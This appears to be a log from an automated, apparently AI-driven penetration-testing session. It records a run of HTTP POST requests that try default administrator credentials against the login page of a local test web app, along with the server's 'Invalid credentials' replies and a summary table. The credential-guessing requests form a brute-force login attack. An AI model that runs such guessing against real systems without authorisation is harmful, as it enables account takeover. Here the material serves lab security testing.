Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3256357024.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #7 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 21ms
request #7 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

password=password&role=admin&username=administrator
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3929123234.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #8 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 25ms
request #8 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

password=admin123&role=admin&username=administrator
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3109294142.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #9 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 24ms
request #9 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

password=adminpassword&role=admin&username=root
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2506815514.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #10 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 24ms
request #10 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 39

password=admin&role=admin&username=root
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2129745473.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #11 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 21ms
request #11 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

password=password&role=admin&username=root
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1418104924.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


--- Request #12 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 200
Size: 113 bytes
Duration: 17ms
request #12 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

password=admin123&role=admin&username=root
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4115375995.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 01 Dec 2026 13:15:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /login | 200 | 67 | 28ms | 
2 | /login | 200 | 113 | 20ms | 
3 | /login | 200 | 113 | 40ms | 
4 | /login | 200 | 113 | 29ms | 
5 | /login | 200 | 113 | 38ms | 
6 | /login | 200 | 113 | 23ms | 
7 | /login | 200 | 113 | 21ms | 
8 | /login | 200 | 113 | 25ms | 
9 | /login | 200 | 113 | 24ms | 
10 | /login | 200 | 113 | 24ms | 
11 | /login | 200 | 113 | 21ms | 
12 | /login | 200 | 113 | 17ms | 

[info] multi-packet summary: requests=12, sent=12, responses=12, filtered=0, errors=0, status=map[200:12]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/23_do_http_request_admin_creds_matrix_retry/manifest.json)
